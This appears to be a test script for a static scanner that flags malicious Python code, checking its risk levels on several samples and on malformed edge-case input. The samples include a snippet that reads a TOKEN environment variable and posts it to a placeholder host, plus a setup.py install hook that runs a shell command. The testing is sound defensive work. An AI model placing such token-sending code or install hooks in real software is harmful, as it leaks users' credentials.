"""End-to-end six scenario verifier with explicit PASS/FAIL output."""
import ast, sys
from pathlib import Path
sys.path.insert(0,str(Path(__file__).resolve().parents[1]))
from src.scanner import scan_text, obfuscate_python_code
from src.ast_parser import parse_source
from src.feature_extractor import extract

scenarios=[
 ('Benign',"import json\nx=json.dumps({'ok':True})",'LOW'),
 ('Hard benign',"import os, requests\nmode=os.environ.get('MODE', 'local')\nresponse=requests.get('https://example.invalid/status', timeout=3)",'LOW'),
 ('Credential exfiltrator',"import os,requests\ns=os.getenv('TOKEN')\nrequests.post('https://example.invalid',data=s)",'HIGH'),
 ('Obfuscation stress',"import os as q, requests as r\nx=q.getenv('TOKEN')\nr.post('https://example.invalid',data=x)",'HIGH'),
 ('Malicious setup hook',"import os\nfrom setuptools import setup\ndef install(): os.system('echo sample')\nsetup(name='demo',cmdclass={'install':install})",'HIGH'),
]
def main():
    failed=0
    for name,code,want in scenarios:
        try:
            if name=='Obfuscation stress':
                obf=obfuscate_python_code(code); orig=extract(parse_source(code),code)[1]; after=extract(parse_source(obf),obf)[1]; assert orig==after
            out=scan_text(code,'setup.py' if name.startswith('Malicious') else '<sample>'); assert out['status']=='OK' and out['level']==want, f"expected {want}, got {out.get('level')}"
            if name=='Credential exfiltrator': assert out['reasons'] and out['evidence']['closest_source_sink']
            print(f"PASS {name}: {out['level']} risk ({out['risk']}%)")
        except Exception as e: failed+=1; print(f'FAIL {name}: {e}')
    # Edge group: all must be gracefully handled.
    try:
        assert scan_text('')['status']=='EMPTY_OR_NO_AST_NODES'
        assert scan_text('def x(:')['status']=='PARSE_ERROR'
        assert scan_text("x='\0'")['features']['has_null_bytes_or_encoding_anomaly']==1
        assert scan_text('x='+'('*400+'1'+')'*400)['status'] in ('OK','PARSE_ERROR')
        print('PASS Edge-case torture: empty, syntax, NUL, deeply nested source')
    except Exception as e:failed+=1;print(f'FAIL Edge-case torture: {e}')
    print(f'Overall: {len(scenarios)+1-failed}/{len(scenarios)+1} scenarios passed')
    return int(failed>0)
if __name__=='__main__':raise SystemExit(main())
